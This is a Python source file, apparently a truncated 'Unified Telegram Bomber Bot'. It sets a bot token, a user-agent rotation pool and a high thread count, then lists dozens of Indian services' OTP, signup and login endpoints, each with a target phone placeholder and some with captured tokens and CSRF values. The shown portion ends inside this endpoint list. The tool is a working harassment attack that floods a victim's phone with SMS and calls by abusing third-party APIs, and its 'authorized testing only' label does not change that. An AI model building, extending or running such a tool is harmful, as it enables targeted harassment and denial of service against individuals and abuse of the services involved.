#!/usr/bin/env python3
"""
Unified Telegram Bomber Bot
python-telegram-bot 22.5 / requests 2.32.5
SMS + Call endpoints, thread pool, inline + bottom menu.
Authorized testing only.
"""

import asyncio
import logging
import random
import threading
import time

import requests
from requests.adapters import HTTPAdapter

from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    ReplyKeyboardMarkup, KeyboardButton, BotCommand,
)
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, ContextTypes, filters,
)

# ══════════════════════════════════════════════════════════════
# CONFIG
# ══════════════════════════════════════════════════════════════
BOT_TOKEN = "9007829948:AAF33Ef19MY7geV_WIrEnqWpBhzBm2V3j0A"
DEFAULT_THREADS = 200
MAX_THREADS = 500
STATS_REFRESH = 2.0

logging.basicConfig(
    format="%(asctime)s — %(name)s — %(levelname)s — %(message)s",
    level=logging.INFO,
)
log = logging.getLogger(__name__)

# ══════════════════════════════════════════════════════════════
# UA POOL (no fake_useragent dependency)
# ══════════════════════════════════════════════════════════════
UA_POOL = [
    "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 10) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36",
]

user_agents = [random.choice(UA_POOL) for _ in range(200)]

# ══════════════════════════════════════════════════════════════
# ENDPOINTS — apni purani list yahan paste karo
# ══════════════════════════════════════════════════════════════
endpoints = [
    {"url": "https://api.hotstar.com/um/v3/users/037a0fe368304ec798c3a1480936a112/register?register-by=phone_otp", "method": "PUT", "headers": {"Host": "api.hotstar.com", "x-hs-usertoken": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJ1bV9hY2Nlc3MiLCJleHAiOjE2MDE1NjE4NTksImlhdCI6MTYwMDk1NzA1OSwiaXNzIjoiVFMiLCJzdWIiOiJ7XCJoSWRcIjpcIjAzN2EwZmUzNjgzMDRlYzc5OGMzYTE0ODA5MzZhMTEyXCIsXCJwSWRcIjpcImQzZmU0ZDAyMzYxODRhNGFiYmE0M2Q0MDY2Y2RhYjBkXCIsXCJuYW1lXCI6XCJHdWVzdCBVc2VyXCIsXCJpcFwiOlwiMjQwOTo0MDYzOjRlMmI6N2FmZjo6NDc0OToyYTBjXCIsXCJjb3VudHJ5Q29kZVwiOlwiaW5cIixcImN1c3RvbWVyVHlwZVwiOlwibnVcIixcInR5cGVcIjpcImd1ZXN0XCIsXCJpc0VtYWlsVmVyaWZpZWRcIjpmYWxzZSxcImlzUGhvbmVWZXJpZmllZFwiOmZhbHNlLFwiZGV2aWNlSWRcIjpcImZhYTg4ZjA1LTc0MzItNDEwMy05ODg2LTdiZDkzNGY1YzNhMVwiLFwicHJvZmlsZVwiOlwiQURVTFRcIixcInZlcnNpb25cIjpcInYyXCIsXCJzdWJzY3JpcHRpb25zXCI6e1wiaW5cIjp7fX0sXCJpc3N1ZWRBdFwiOjE2MDA5NTcwNTkwOTh9IiwidmVyc2lvbiI6IjFfMCJ9.UJP1xZvNR_mGEN4ZVswMkkb1VZhHJL60XtObL48Izcc", "content-type": "application/json", "x-hs-platform": "PCTV", "x-country-code": "IN", "x-hs-device-id": "faa88f05-7432-4103-9886-7bd934f5c3a1", "hotstarauth": "st=1600957099~exp=1600963099~acl=/um/v3/*~hmac=dc2680f8d081c49647a2cfe43d4f67b015729c23514d944d46281373208e951d", "x-hs-appversion": "5.0.40", "x-request-id": "faa88f05-7432-4103-9886-7bd934f5c3a1", "origin": "https://www.hotstar.com", "referer": "https://www.hotstar.com/in/subscribe/sign-in"}, "json": {"phone_number": "REPLACE_WITH_TARGET", "country_prefix": "91"}},
    {"url": "https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=IN", "method": "POST", "headers": {"Host": "api.cloud.altbalaji.com", "X-API-KEY": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ik1TalA5OXV4OGhLazFrS1UifQ.eyJwaG9uZV9udW1iZXIiOiI5NTE5ODc0NzA0IiwiY291bnRyeV9jb2RlIjoiOTEiLCJwbGF0Zm9ybSI6IndlYiIsImV4cCI6MTYwMTA0MzI4OTEyN30.oNzgLsMqF8n9jroKUG9F3cXR90Wm1OyJLvVuG-XaklE", "Content-Type": "application/json", "Origin": "https://www.altbalaji.com", "Referer": "https://www.altbalaji.com/user-detail?pid=NTU%3D"}, "json": {"phone_number": "REPLACE_WITH_TARGET", "country_code": "91", "platform": "web", "exp": 1601043289127}},
    {"url": "https://us-central1-vootdev.cloudfunctions.net/usersV3/v3/checkUser", "method": "POST", "headers": {"Host": "us-central1-vootdev.cloudfunctions.net", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://www.voot.com", "Referer": "https://www.voot.com/"}, "json": {"type": "mobile", "mobile": "REPLACE_WITH_TARGET", "countryCode": "+91"}},
    {"url": "https://apiv2.sonyliv.com/AGL/1.6/A/ENG/WEB/IN/CREATEOTP", "method": "POST", "headers": {"Host": "apiv2.sonyliv.com", "device_id": "5836d9e1f6cb4f029bb44161b37c4fa0-1600956156120", "security_token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjE2MDA5NTYxMDgsImV4cCI6MTYwMjI1MjEwOCwiYXVkIjoiKi5zb255bGl2LmNvbSIsImlzcyI6IlNvbnlMSVYiLCJzdWIiOiJzb21lQHNldGluZGlhLmNvbSJ9.I8vEXYZ4J6shgQzIOLWTq8ig7WALBfj42Bng0hPG8DKJjM5iEKrUL3uhK0KrUdR_K-_ZygrGjaLzMxsP4-n3iR7Tiof_uSjNZ9-LntnHGDB1yTASX4ix4luUOew547IpjalclVbpR0-eJ3HTaFaSkM06L0ahK9Xj5GUxfxGLODv0ROYLMR26v0BF6z23pl1M-_C9voY_HJ6R_aZ4jItQjeJre11NxHcPnf8rU16QDIn6Oxxw5fHCaVpFRIWfs_3BdTz2fONzIO7o0n-sJk8w_TnFQy--8QQ6ZWIL1snd1v-2jvh4L59zjy5TVZJopmWnUUUxWRtiTQzGvx-ifqjUEaZBujHS8Ll1g5bp5oiWYfUEJskP3kPa7iopY19B6Xp_ondgsbW34tpX6uyZ5ZcW58E9wVyNwNmhcanWySxoPjI_Ng0dhXD5H03Z9yfbe6RnZcealVYBmD6ogTdh4V6Q41IyZcPOQelKNJT0XCwzExpZUQ4Ly7VTZIk8j4PFuJvmgFA6CvnYIjf0rAZR9cnLBq7quU4W9n07ngSsBuVG7KRGxV9qB98goaGrgepx0EJH-kAIWsfyWEdORLCLo-FykORLUXPFOEULd2rINn5i_mspSkyg6_UUHUWV8nMqhyjP4zVLeIMXyNusDLSMHvW5PmpBVDSNl-oWkr4dITLE_cc", "Content-Type": "application/json", "session_id": "cc86326a51504133bacd3ce4f796e1cf-1600956156256", "x-via-device": "true", "app_version": "3.1.20", "Origin": "https://www.sonyliv.com", "Referer": "https://www.sonyliv.com/"}, "json": {"channelPartnerID": "MSMIND", "mobileNumber": "REPLACE_WITH_TARGET", "country": "IN", "timestamp": "2020-09-24T14:03:03.505Z"}},
    {"url": "https://mobile.medplusindia.com/mobilemvc/profile/register.mbl", "method": "POST", "headers": {"Host": "mobile.medplusindia.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.medplusmart.com", "Referer": "https://www.medplusmart.com/"}, "data": "recieveUpdates=1&firstName=Tsunami&lastName=Bomber&emailId=tsunami@gmail.com&password=U7d5iChk9ZWzrv%24&confirmpwd=U7d5iChk9ZWzrv%24&mobileNumber=REPLACE_WITH_TARGET&SESSIONID=17C83B4A90182E8DA6F4F15755A43027&isCordova=false&isPhonepeSwitch=false"},
    {"url": "https://webapi.apollo247.com/", "method": "POST", "headers": {"Host": "webapi.apollo247.com", "Authorization": "Bearer 3d1833da7020e0602165529446587434", "Content-Type": "application/json", "Origin": "https://www.apollo247.com", "Referer": "https://www.apollo247.com/medicines"}, "json": {"operationName": "Login", "variables": {"mobileNumber": "+91REPLACE_WITH_TARGET", "loginType": "PATIENT"}, "query": "query Login($mobileNumber: String!, $loginType: LOGIN_TYPE!) {\n  login(mobileNumber: $mobileNumber, loginType: $loginType) {\nstatus\nmessage\nloginId\n__typename\n  }\n}\n"}},
    {"url": "https://m.netmeds.com/mst/rest/v1/id/details/REPLACE_WITH_TARGET", "method": "GET", "headers": {"Host": "m.netmeds.com", "Referer": "https://m.netmeds.com/customer/account/login"}},
    {"url": "https://getinstacash.in/sell/getData.php", "method": "POST", "headers": {"Host": "getinstacash.in", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://getinstacash.in", "Referer": "https://getinstacash.in/sell/login", "X-Requested-With": "XMLHttpRequest"}, "data": "type=sendOTP&mobile=REPLACE_WITH_TARGET"},
    {"url": "https://www.fbbonline.in/customer/account/GenerateOtp", "method": "POST", "headers": {"Host": "www.fbbonline.in", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "X-Requested-With": "XMLHttpRequest", "Origin": "https://www.fbbonline.in", "Referer": "https://www.fbbonline.in/customer/account/create"}, "data": "YII_CSRF_TOKEN=6ea54179a7dc67c7ed0d6847f76d6204320976eb&RegistrationForm%5Bsignup_page%5D=1&RegistrationForm%5Bcontact_number%5D=REPLACE_WITH_TARGET&RegistrationForm%5Bvalid_mobile%5D=1&RegistrationForm%5Bemail%5D=tsunami%40gmail.com&RegistrationForm%5Bvalid_email%5D=1&RegistrationForm%5Bfirst_name%5D=hdhdhd&RegistrationForm%5Blast_name%5D=bsbdb&RegistrationForm%5Bpassword%5D=hdhdbfbfv&RegistrationForm%5Btc_opt_in%5D=on&validate_otp="},
    {"url": "https://grofers.com/v2/accounts/", "method": "POST", "headers": {"Host": "grofers.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://grofers.com", "Referer": "https://grofers.com/", "device_id": "a11f656b-422e-4617-953b-c350d517467d", "auth_key": "57546838840176547788289acae69dd58e49de36b8d924c34e4310ec45824e13", "app_client": "consumer_web"}, "data": "user_phone=REPLACE_WITH_TARGET"},
    {"url": "https://m.snapdeal.com/signupCompleteAjax", "method": "POST", "headers": {"Host": "m.snapdeal.com", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://m.snapdeal.com", "Referer": "https://m.snapdeal.com/signin"}, "data": "j_password=null&j_mobilenumber=REPLACE_WITH_TARGET&agree=true&j_confpassword=null&journey=mobile&numberEdit=false&swp=true&j_fullname=uyuhyntuhy"},
    {"url": "https://www.zomato.com/webroutes/auth/login", "method": "POST", "headers": {"Host": "www.zomato.com", "x-zomato-csrft": "a6b0c09972b2bdd30c9c1b6552caee5d", "Content-Type": "application/json", "Origin": "https://www.zomato.com", "Referer": "https://www.zomato.com/kanpur"}, "json": {"country_id": 1, "phone": "REPLACE_WITH_TARGET", "verification_type": "sms", "method": "phone"}},
    {"url": "https://www.cuemath.com/api/v4/parents/", "method": "POST", "headers": {"Host": "www.cuemath.com", "Content-Type": "application/JSON", "Origin": "https://www.cuemath.com", "Referer": "https://www.cuemath.com/"}, "json": {"intl_mobile": {"phone": ""}, "phone": "REPLACE_WITH_TARGET", "email": "nsbd@dn.djs", "full_name": "hdhdhdg", "place_id": "ChIJYYhT3gl3AjoRUDlkL1i5oIk", "timezone": "Asia/Calcutta", "detail_source": "CMO_2020", "form_fields": "full_name,phone,email,place_id"}},
    {"url": "https://www.dream11.com/graphql/mutation/pwa/register", "method": "POST", "headers": {"Host": "www.dream11.com", "device": "pwa", "x-csrf": "fb1f1947-4547-392d-9a28-a9de30d9e766", "Content-Type": "application/json", "Origin": "https://www.dream11.com", "Referer": "https://www.dream11.com/register"}, "json": {"query": "mutation register( $email: String! $mobileNumber: String! $password: String! $site: String) { registerSendOTPMutation( email: $email mobileNumber: $mobileNumber password: $password site: $site ) { message }}", "variables": {"email": "tsunami@gmail.com", "mobileNumber": "REPLACE_WITH_TARGET", "password": "tsunami@123astronomia"}}},
    {"url": "https://doubtnut.com/api/v1/user/login", "method": "POST", "headers": {"Host": "doubtnut.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://doubtnut.com", "Referer": "https://doubtnut.com/login"}, "data": "phone=REPLACE_WITH_TARGET"},
    {"url": "https://user.vedantu.com/user/preLoginVerification", "method": "POST", "headers": {"Host": "user.vedantu.com", "Content-Type": "application/json", "Origin": "https://www.vedantu.com", "Referer": "https://www.vedantu.com/"}, "json": {"email": None, "phoneCode": "+91", "phoneNumber": "REPLACE_WITH_TARGET", "ver": "11.345"}},
    {"url": "https://unacademy.com/api/v3/user/user_check/", "method": "POST", "headers": {"Host": "unacademy.com", "Authorization": "Bearer undefined", "Content-Type": "application/json", "Origin": "https://unacademy.com", "Referer": "https://unacademy.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country_code": "IN", "otp_type": 1, "email": "", "send_otp": True, "is_un_teach_user": False}},
    {"url": "https://bcas-prod.byjusweb.com/api/send-otp", "method": "POST", "headers": {"Host": "bcas-prod.byjusweb.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://byjus.com", "Referer": "https://byjus.com/"}, "data": "phoneNumber=REPLACE_WITH_TARGET&page=free-trial-classes"},
    {"url": "https://m.redbus.in/api/getOtp?number=REPLACE_WITH_TARGET&cc=91&whatsAppOpted=undefined", "method": "GET", "headers": {"Host": "m.redbus.in", "Referer": "https://m.redbus.in/preregister"}},
    {"url": "https://www.careers360.com/ajax/no-cache/user/otp-send", "method": "POST", "headers": {"Host": "www.careers360.com", "X-CSRFToken": "9tKY96jb358WKiZBMwhz2EcranwljWDbxdqrQCnvqQWXNGbIvtfEQQLCbrzA8ssj", "X-Requested-With": "XMLHttpRequest", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://www.careers360.com", "Referer": "https://www.careers360.com/user/otp-verify/"}, "data": "mobile_number=REPLACE_WITH_TARGET&method=call&uid=12692588"},
    {"url": "https://api.coolwinks.com/api/accounts/is_already_registered/?username=REPLACE_WITH_TARGET", "method": "GET", "headers": {"Host": "api.coolwinks.com", "Origin": "https://www.coolwinks.com", "Referer": "https://www.coolwinks.com/"}},
    {"url": "https://webapi.cansell.in/api/User/SignUp", "method": "POST", "headers": {"Host": "webapi.cansell.in", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://m.cansell.in", "Referer": "https://m.cansell.in/register"}, "json": {"name": "Uwusjsj", "surname": "wjeshs", "email": "hsjs@gmail.com", "phone": "REPLACE_WITH_TARGET", "password": "eeeeee"}},
    {"url": "https://jsso1.indiatimes.com/sso/crossapp/identity/native/registerOnlyMobile", "method": "POST", "headers": {"Host": "jsso1.indiatimes.com", "Content-Type": "application/json; charset=utf-8", "appVersion": "8.9.0", "channel": "gaana.com", "tgid": "j9qcq0z2ur4llq2a58qqmag2", "sdkVersion": "1.0", "appVersionCode": "933", "deviceId": "j9qcq0z2ur4llq2a58qqmag2", "platform": "android", "sdkVersionCode": "1"}, "json": {"mobile": "+91-REPLACE_WITH_TARGET"}},
    {"url": "https://1.rome.api.flipkart.com/1/action/view", "method": "POST", "headers": {"Host": "1.rome.api.flipkart.com", "Content-Type": "application/json", "Origin": "https://www.flipkart.com", "Referer": "https://www.flipkart.com/login", "x-user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36"}, "json": {"actionRequestContext": {"type": "LOGIN_IDENTITY_VERIFY", "loginIdPrefix": "+91", "loginId": "REPLACE_WITH_TARGET", "loginType": "MOBILE", "verificationType": "OTP", "screenName": "LOGIN_V4_MOBILE", "sourceContext": "DEFAULT"}}},
    {"url": "https://ullu.app/ulluCore/api/v1/otp/sendRegisterOTP?mobileNumber=REPLACE_WITH_TARGET", "method": "POST", "headers": {"Host": "ullu.app", "Origin": "https://ullu.app", "Referer": "https://ullu.app/"}},
    {"url": "https://accounts.paytm.com/v2/api/register", "method": "POST", "headers": {"Host": "accounts.paytm.com", "Content-Type": "application/json", "Origin": "https://accounts.paytm.com", "Referer": "https://accounts.paytm.com/"}, "json": {"email": "", "mobile": "REPLACE_WITH_TARGET", "loginPassword": "Pura@1090", "clientId": "paytm-web-secure", "scope": "paytm", "state": "", "responseType": "code", "theme": "mp-html5", "dob_agreement": True}},
    {"url": "https://ogonn.in/otp", "method": "POST", "headers": {"Host": "ogonn.in", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://ogonn.in", "Referer": "https://ogonn.in/login", "X-Requested-With": "XMLHttpRequest"}, "data": "_token=I10LMVWBAN1c30T8SbgVHHvlKFTgTU1iFTm7hlfl&mobile=REPLACE_WITH_TARGET"},
    {"url": "https://digital.aakash.ac.in/signup-otp-verify", "method": "POST", "headers": {"Host": "digital.aakash.ac.in", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://digital.aakash.ac.in", "Referer": "https://digital.aakash.ac.in/user/register", "X-Requested-With": "XMLHttpRequest"}, "data": "&mobileval=REPLACE_WITH_TARGET"},
    {"url": "https://www.swiggy.com/mapi/auth/signup", "method": "POST", "headers": {"Host": "www.swiggy.com", "Content-Type": "application/json", "Origin": "https://www.swiggy.com", "Referer": "https://www.swiggy.com/auth/register"}, "json": {"name": "dbdbdbd", "email": "tsunami@gmail.com", "password": "sndndndbdj283jsbsbs", "referral_code": "", "mobile": "REPLACE_WITH_TARGET", "_csrf": "jK7JY3E9u8xJ-1Q_DUwsGnPDhccbB4rGz0dKIbfk"}},
    {"url": "https://www.limeroad.com/auth/get_uuid_v2?ajax=true", "method": "POST", "headers": {"Host": "www.limeroad.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.limeroad.com", "Referer": "https://www.limeroad.com/"}, "data": "utf8=%E2%9C%93&authenticity_token=6686Dtpby7plpvjXr5%2Fe8oyPdiQ3Weta9Y9ydzSRP64%3D&user_id=REPLACE_WITH_TARGET"},
    {"url": "https://www.cilory.com/app/w/auth/soft", "method": "POST", "headers": {"Host": "www.cilory.com", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://www.cilory.com", "Referer": "https://www.cilory.com/authentication"}, "json": {"mobile": "REPLACE_WITH_TARGET"}},
    {"url": "https://login.web.ajio.com/api/auth/signupSendOTP", "method": "POST", "headers": {"Host": "login.web.ajio.com", "Content-Type": "application/json", "Origin": "https://www.ajio.com", "Referer": "https://www.ajio.com/signup"}, "json": {"firstName": "Tsunami Bomber", "login": "tsunami@gmail.com", "password": "kd34646@3131nxnxn", "genderType": "", "mobileNumber": "REPLACE_WITH_TARGET", "requestType": "SENDOTP"}},
    {"url": "https://in.bookmyshow.com/pwa/api/uapi/otp/send", "method": "POST", "headers": {"Host": "in.bookmyshow.com", "Content-Type": "application/json", "Origin": "https://in.bookmyshow.com", "Referer": "https://in.bookmyshow.com/login/otp"}, "json": {"channel": "phone", "subChannel": "sms", "details": {"phone": "REPLACE_WITH_TARGET", "origin": "https://in.bookmyshow.com"}}},
    {"url": "https://www.bigbasket.com/mapi/v4.0.0/member-svc/otp/send/", "method": "POST", "headers": {"Host": "www.bigbasket.com", "Content-Type": "application/json", "Origin": "https://www.bigbasket.com", "Referer": "https://www.bigbasket.com/auth/login/", "x-channel": "BB-PWA"}, "json": {"identifier": "REPLACE_WITH_TARGET"}},
    {"url": "https://cod.flomattress.com/api/otp", "method": "POST", "headers": {"Host": "cod.flomattress.com", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://www.flomattress.com", "Referer": "https://www.flomattress.com/account/register"}, "data": "number=REPLACE_WITH_TARGET&store=hushbedding.myshopify.com"},
    {"url": "https://m.banggood.in/index.php?com=login&t=sendMtSms&c=api", "method": "POST", "headers": {"Host": "m.banggood.in", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://m.banggood.in", "Referer": "https://m.banggood.in/login.html"}, "data": "mobilePhone=REPLACE_WITH_TARGET&countryPhoneCode=91&type=1&verifyCode=KmUu"},
    {"url": "https://api.lenskart.com/v2/customers/sendOtp", "method": "POST", "headers": {"Host": "api.lenskart.com", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://www.lenskart.com", "Referer": "https://www.lenskart.com/customer/account/login", "x-api-client": "mobilesite"}, "json": {"telephone": "REPLACE_WITH_TARGET"}},
    {"url": "https://www.urbanclap.com/api/v2/growth/profile/generateOTP", "method": "POST", "headers": {"Host": "www.urbanclap.com", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://www.urbancompany.com", "Referer": "https://www.urbancompany.com/"}, "json": {"country_id": "IND", "phone": {"isd_code": "+91", "phone_wo_isd": "REPLACE_WITH_TARGET"}, "device_type": "customer"}},
    {"url": "https://www.quikr.com/core/sendOtp", "method": "POST", "headers": {"Host": "www.quikr.com", "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8", "Origin": "https://www.quikr.com", "Referer": "https://www.quikr.com/SignIn"}, "data": "user=REPLACE_WITH_TARGET"},
    {"url": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/save-home-mobile.action", "method": "POST", "headers": {"Host": "www.kotak.com", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://www.kotak.com", "Referer": "https://www.kotak.com/"}, "data": "cust_full_name=Tsunami+Bomber&cust_email=tsunami%40gmail.com&cust_mobile=REPLACE_WITH_TARGET&cust_political_disclaimer=Yes&cust_fatca_disclaimer=Yes"},
    {"url": "https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/resend-otp0on-call.action", "method": "POST", "headers": {"Host": "www.kotak.com", "Origin": "https://www.kotak.com", "Referer": "https://www.kotak.com/"}},
    {"url": "https://m.happyeasygo.com/heg_api/user/sendRegisterOTP.do?phone=91%20REPLACE_WITH_TARGET&verifycode=FDCA", "method": "GET", "headers": {"Host": "m.happyeasygo.com", "Referer": "https://m.happyeasygo.com/register", "x-device": "mobile"}},
    {"url": "https://mapi.makemytrip.com/ext/web/pwa/isUserRegistered?region=in&language=eng&currency=inr", "method": "POST", "headers": {"Host": "mapi.makemytrip.com", "Content-Type": "application/json", "Origin": "https://www.makemytrip.com", "Referer": "https://www.makemytrip.com/", "region": "in"}, "json": {"loginId": "REPLACE_WITH_TARGET", "type": "MOBILE", "version": 2, "countryCode": "91"}},
    {"url": "https://accounts.olacabs.com/api/login", "method": "POST", "headers": {"Host": "accounts.olacabs.com", "Content-Type": "application/json", "Origin": "https://accounts.olacabs.com", "Referer": "https://accounts.olacabs.com/", "x-requested-with": "XMLHttpRequest"}, "json": {"mobileNumber": "REPLACE_WITH_TARGET", "dialingCode": "+91", "countryCode": "IN", "headers": {}}},
    {"url": "https://mybookings.easemytrip.com/MyBooking/RegisterNewUser/", "method": "POST", "headers": {"Host": "mybookings.easemytrip.com", "Content-Type": "application/json; charset=UTF-8", "Origin": "https://mybookings.easemytrip.com", "Referer": "https://mybookings.easemytrip.com/MyBooking/Profile", "X-Requested-With": "XMLHttpRequest"}, "json": {"emailph": "+91REPLACE_WITH_TARGET"}},
    {"url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en", "method": "POST", "headers": {"Host": "www.oyorooms.com", "Content-Type": "text/plain;charset=UTF-8", "Origin": "https://www.oyorooms.com", "Referer": "https://www.oyorooms.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country_code": "+91", "nod": 4}},
    {"url": "https://api.dominos.co.in/loginhandler/forgotpassword", "method": "POST", "headers": {"Host": "api.dominos.co.in", "Content-Type": "application/json", "Origin": "https://m.dominos.co.in", "Referer": "https://m.dominos.co.in/"}, "json": {"lastName": "", "mobile": "REPLACE_WITH_TARGET", "firstName": ""}},
    {"url": "https://api.pizzahut.io/v1/otp/generate", "method": "POST", "headers": {"Host": "api.pizzahut.io", "Content-Type": "application/json; charset=utf-8", "Origin": "https://www.pizzahut.co.in", "Referer": "https://www.pizzahut.co.in/"}, "json": {"phone": "+91REPLACE_WITH_TARGET"}},
    {"url": "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin", "method": "POST", "headers": {"Host": "online.kfc.co.in", "Content-Type": "application/json;charset=UTF-8", "Origin": "https://online.kfc.co.in", "Referer": "https://online.kfc.co.in/login"}, "json": {"phoneNumber": "REPLACE_WITH_TARGET", "AuthorizedFor": "3", "Resend": "false"}},
    {"url": "https://consumer-apis.burgerking.in/api/v1/user/signUp", "method": "POST", "headers": {"Host": "consumer-apis.burgerking.in", "Content-Type": "application/json", "Origin": "https://www.burgerking.in", "Referer": "https://www.burgerking.in/", "platform": "web", "type": "dinein"}, "json": {"phone_no": "REPLACE_WITH_TARGET"}},
    {"url": "https://www.dineout.co.in/xhrajaxrequest/user_signup", "method": "POST", "headers": {"Host": "www.dineout.co.in", "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8", "Origin": "https://www.dineout.co.in", "Referer": "https://www.dineout.co.in/", "X-Requested-With": "XMLHttpRequest"}, "data": "name=Tsunami+Bomber&email=tsunami%40gmail.com&phone=REPLACE_WITH_TARGET"},
    {"url": "https://www.purplle.com/api/account/authorization/send_otp?phone=REPLACE_WITH_TARGET&action=register", "method": "GET", "headers": {"Host": "www.purplle.com", "Referer": "https://www.purplle.com/login"}},
    {"url": "https://www.angelbroking.com/form-gateways/oda-form.php", "method": "POST", "headers": {"Host": "www.angelbroking.com", "Content-Type": "application/x-www-form-urlencoded", "Origin": "https://www.angelbroking.com", "Referer": "https://www.angelbroking.com/open-demat-account"}, "data": "name=Tsunami+Bomber&mobile=REPLACE_WITH_TARGET&city=pune&web_placement_id=21"},
    {"url": "http://asvmfaizabad.org/register.php", "method": "POST", "headers": {"Host": "asvmfaizabad.org", "Content-Type": "application/x-www-form-urlencoded", "Origin": "http://asvmfaizabad.org", "Referer": "http://asvmfaizabad.org/register.php"}, "data": "sname=Tsunami&sclass=XII&sphone=REPLACE_WITH_TARGET&spassword=tsunamiastronomia&ssection=A&submit="},
    {"url": "https://www.tatacliq.com/api/v1/otp/send", "method": "POST", "headers": {"Host": "www.tatacliq.com", "Content-Type": "application/json", "Origin": "https://www.tatacliq.com", "Referer": "https://www.tatacliq.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "countryCode": "+91"}},
    {"url": "https://www.myntra.com/api/auth/otp/send", "method": "POST", "headers": {"Host": "www.myntra.com", "Content-Type": "application/json", "Origin": "https://www.myntra.com", "Referer": "https://www.myntra.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.nykaa.com/api/v1/otp/send", "method": "POST", "headers": {"Host": "www.nykaa.com", "Content-Type": "application/json", "Origin": "https://www.nykaa.com", "Referer": "https://www.nykaa.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country_code": "91"}},
    {"url": "https://api.pharmeasy.in/api/v1/otp/send", "method": "POST", "headers": {"Host": "api.pharmeasy.in", "Content-Type": "application/json", "Origin": "https://www.pharmeasy.in", "Referer": "https://www.pharmeasy.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://api.1mg.com/api/v1/otp/send", "method": "POST", "headers": {"Host": "api.1mg.com", "Content-Type": "application/json", "Origin": "https://www.1mg.com", "Referer": "https://www.1mg.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.healthkart.com/api/otp/send", "method": "POST", "headers": {"Host": "www.healthkart.com", "Content-Type": "application/json", "Origin": "https://www.healthkart.com", "Referer": "https://www.healthkart.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://api.cult.fit/api/v1/otp/send", "method": "POST", "headers": {"Host": "api.cult.fit", "Content-Type": "application/json", "Origin": "https://www.cult.fit", "Referer": "https://www.cult.fit/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.fabindia.com/api/otp/send", "method": "POST", "headers": {"Host": "www.fabindia.com", "Content-Type": "application/json", "Origin": "https://www.fabindia.com", "Referer": "https://www.fabindia.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.pepperfry.com/api/otp/send", "method": "POST", "headers": {"Host": "www.pepperfry.com", "Content-Type": "application/json", "Origin": "https://www.pepperfry.com", "Referer": "https://www.pepperfry.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "country": "IN"}},
    {"url": "https://www.firstcry.com/api/otp/send", "method": "POST", "headers": {"Host": "www.firstcry.com", "Content-Type": "application/json", "Origin": "https://www.firstcry.com", "Referer": "https://www.firstcry.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "country": "IN"}},
